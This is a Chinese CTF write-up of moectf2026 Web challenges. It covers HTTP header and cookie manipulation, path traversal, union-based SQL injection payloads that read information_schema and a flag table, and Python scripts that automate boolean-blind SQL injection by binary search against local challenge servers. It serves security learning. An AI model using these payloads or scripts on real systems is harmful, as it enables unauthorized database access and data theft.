---
title: "moectf2026WebWP"
tags:
  - ctf
  - moectf
---

# moectf2026WebWP

### >>归途

> 考察知识点:http协议基础,禁止爬虫访问

在控制台可以发现第一个key：`Key1-N2ghNUkkTQ==`

以及源代码中的:`Key2-QDBtNG9k`

在网络一栏一直在发送:`getKey?id=3`,查看响应得到第三个key:`Key3-M0szeUVuKw==`

尝试通过get拿到第四个key:`Key4-ZXJUaDFzbGE=`

提示检查http的头,通过curl指令查看,得到第五个key:`Key5-ITkzdA==`

并且提示post,使用hackbar发送post:

```text
id=4
```

得到第六个key:`Key6-ZnwxbGFA`

提示登录,进入`/login`

登录后提示将cookie改为admin,得到第七个key:`Key7-NGFAZzY5Nmc5`

提示'限制爬虫访问的内容的文件',查看`/robots.txt`,得到url`/f13ggggg`,进入.

提示将所有key用base64解码.拼接得到:

```text
7h!5I$M@0m4od3K3yEn+erTh1sla!93tf|1la@4a@g696g9
```

上传,得到flag:

```text
moectf{355a16a7-cbc9-e772-1044-6565e83824df}
```

谢谢猫猫~

### >>当零来敲门

先发一个1,拦截请求,发现指向的url是`/chat`,发送的内容是一个json:``{"user": "挑战者", "msg": 1}

尝试使用python写一个脚本,自动发送1到500

```python
import requests

url = "http://127.0.0.1:31036/chat"
s = requests.Session()

def intac():
    for i in range(1, 501):
        r = s.post(url, json={"user": "1", "msg": i})
        print(i, r.status_code, r.text[:80])
        if ("fail" in r.text):
            intac()

intac()
```

(第一次是可以的,但是后面发现时间太长了,可能风水不好(?))

### >>古籍翻阅

题目给的文件中有所有古籍的url,尝试自动化查看其中**有意义内容**的url

首先是怎么一行一行提取url,首先打开文件:

```python
all_url=[]
with open("guji_catalog.txt",encoding="utf-8") as f:
    for line in f:
        url=line.strip()
        all_url.append(url)
```

`.strip()`去掉前后空白,`line`就是一行一行读取,最后全部打包到`all_url`数组里面

思路是检查文件里有无`404 - 此卷散佚`字段,如下:

```python
import requests

from moectf.当零来敲门 import data

all_url=[]
with open("guji_catalog.txt",encoding="utf-8") as f:
    for line in f:
        u=line.strip()
        all_url.append(u)

url="http://127.0.0.1:59188/read?book="
for i in all_url:
    r=requests.get(url+i)
    text=r.text
    if("404 - 此卷散佚" in text):
        continue
    print(r.text)
```

等扫完就可以发现编号`0737`的孤本内容不同:

```text
其实flag藏在了根目录下，去看看根目录吧
```

提示通过**路径穿越**找到根目录下的flag,于是进入`../../flag`就可以得到flag:

```text
moectf{re@d_the_r00t_5utr4_w1th_path_tr4v3r5@l}
```

---

顺便学习一下**文件读取**：

基本打开：

```python
f=open("file.txt","r",encoding="utf-8")
content=f.read()
f.close()    #手动关
```

with语句打开：

```python
with open("file.txt",enconding="utf-8") as f:
    content=f.read()
#自动关
```

以及pathlib的写法：

```python
from pathlib import Path
content=Path("file.txt").read_text(encoding="utf-8")
```

---

`open(file,mode,encoding)`

这里的mode参数有：

| 模式 | 含义         | 文件不存在 | 文件存在     |
| :--- | :----------- | :--------- | :----------- |
| "r"  | 只读（默认） | 报错       | 从头读       |
| "w   | 只写         | 创建       | **清空**后写 |
| "a"  | 追加         | 创建       | 末尾追加     |
| "x"  | 独占创建     | 创建       | 报错         |
| "b"  | 二进制       | —          | —            |
| "+"  | 读写         | —          | —            |
| "rb" | 二进制读     | 报错       | 读           |
| "wb" | 二进制写     | 创建       | 清空         |
| "ab" | 二进制追加   | 创建       | 追加         |

---

`.read()`会一次性读取全部内容

`.readline()`可以一行一行读取

```python
with open("file.txt", encoding="utf-8") as f:
    line1 = f.readline()   # 'line1\n'
    line2 = f.readline()   # 'line2\n'
```

`.readlines()`一次读取所有行

`.splitlines()`按行切割,但是相较于上一个不会带有\n

以及上面用到的方法:

```python
with open("file.txt",encoding="utf-8") as f:
    for line in f:
        print(line.strip())
```

---

`.strip()`去掉首尾空白

`.rstrip()`去掉尾部空白

---

几个实例:

```python
with open("data.txt", encoding="utf-8") as f:
    for line in f:
        line = line.strip()
        if not line:            # 跳过空行
            continue
        if line.startswith("#"):  # 跳过注释
            continue
        print(line)
```

```python
with open("data.txt", encoding="utf-8") as f:
    lines = [line.strip() for line in f if line.strip()]
```

```python
with open("data.txt", encoding="utf-8") as f:
    for i, line in enumerate(f, 1):
        print(f"{i}: {line.strip()}")
```

### >>河湖小盗

提示是sql注入，于是尝试几个payload，发现是数字型注入，并且有回显位，开始查询：

```sql
1  order by 3
```

通过

```sql
1  union select 1,2,3
```

三个回显位都有

```sql
1  union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database()
```

查询到表名：` flag_table,past_paper,public_subjects`

读取查询`flag`表里面的列名:

```sql
1  union select 1,group_concat(column_name),3 from information_schema.columns where table_name='flag_table'
```

查询到列名:`	flag,id`

读取列`flag`:

```sql
1 union select 1,group_concat(flag),3 from flag_table
```

得到flag:

```text
moectf{h3re_i5_your_7e$7_pap3r}
```

### >>江洋大盗

先说结论:数字型 布尔盲注

然后就是写自动脚本:怎么写?

布尔盲注的原理是:通过页面返回的True或False来判断表达式的对错

依次需要得到:表名,列名,最后是这个表内列元素的值

基于**二分查找**,配合`ascii()`函数每个字符猜过去,这就是主要思路.

首先是二分查找部分:

```python
str="abcdefgasdasdawdsadwd"  
#现在我要写一个二分查找  
  
length=len(str)  
text=""  
for i in range(length):  
    lo, hi = 32, 127  
    while lo<hi:  
        mid=(lo+hi)//2  
        if(ord(str[i])>mid):  
            lo=mid+1  
        else:  
            hi=mid  
    text+=chr(lo)  
print(text)
```

然后是几个重要流程：

人工猜猜表长：

```sql
1 and (select length(table_name) from information_schema.tables where table_schema=database() limit 0,1)=10
```

表名长度是10

```sql
1 and (select ascii(substr(table_name,1,1)) from information_schema.tables where table_schema=database() limit 0,1)>10
```

一个猜表名的程序：

```python
import requests  
  
url="http://127.0.0.1:44128/"  
  
len_table_name=10  
  
#检payload是否通过  
def check(payload):  
    r=requests.post(url,data={"id":payload})  
    return not "没有找到匹配记录" in r.text  
  
#二分查找
def binary_research(payload):  
    lo,hi=32,127  
    while lo<hi:  
        mid=(lo+hi)//2  
        if(check(f'{payload}{mid}')):  
            lo=mid+1  
        else:  
            hi=mid  
    return lo  
  
name=""  
for i in range(1,len_table_name+1):  
    payload1=f'1 and (select ascii(substr(table_name,{i},1)) from information_schema.tables where table_schema=database() limit 0,1)>'  
    name+=chr(binary_research(payload1))  
    print(f'we find {name}')  
  
print(name)  
```

查到表名是**flag_table**

然后是列名：

长度是
```sql
1 and (select length(column_name) from information_schema.columns where table_name='flag_table' limit 0,1)=2
```

以及：

```sql
1 and (select length(column_name) from information_schema.columns where table_name='flag_table' limit 1,2)=4
```

稍微改一下就是：

```python
import requests  
  
url="http://127.0.0.1:19282/"  
  
len_column_name=2  
  
#检payload是否通过  
def check(payload):  
    r=requests.post(url,data={"id":payload})  
    return not "没有找到匹配记录" in r.text  
  
#二分查找，  
def binary_research(payload):  
    lo,hi=32,127  
    while lo<hi:  
        mid=(lo+hi)//2  
        if(check(f'{payload}{mid}')):  
            lo=mid+1  
        else:  
            hi=mid  
    return lo  
  
name=""  
for i in range(1,len_column_name+1):  
    payload1=f'1 and (select ascii(substr(column_name,{i},1)) from information_schema.columns where table_name="flag_table" limit 0,1)>'  #这里改一下limit和length就可以查其他的了
    name+=chr(binary_research(payload1))  
    print(f'we find {name}')  
  
print(name)
```

得到列名：id，**flag**

最后就是爆破flag，先猜长度：

```sql
1 and (select length(flag) from flag_table limit 0,1)=74
```
(咋恁长)

```sql
1 and (select ascii(substr(flag,1,1)) from flag_table limit 0,1)>?
```

程序:
```python
import requests  
  
url="http://127.0.0.1:19282/"  
  
len_flag=74  
  
#检payload是否通过  
def check(payload):  
    r=requests.post(url,data={"id":payload})  
    return not "没有找到匹配记录" in r.text  
  
#二分查找，  
def binary_research(payload):  
    lo,hi=32,127  
    while lo<hi:  
        mid=(lo+hi)//2  
        if(check(f'{payload}{mid}')):  
            lo=mid+1  
        else:  
            hi=mid  
    return lo  
  
name=""  
for i in range(1,len_flag+1):  
    payload1=f'1 and (select ascii(substr(flag,{i},1)) from flag_table limit 0,1)>'  
    name+=chr(binary_research(payload1))  
    print(f'we find {name}')  
  
print(name)
```

得到flag
```text
moectf{C0ngr@+u1@7|0ns_8u+_+h3re_wou1d_not_6e_any_pas7_3x@m_pap3r_in_f4ct}
```


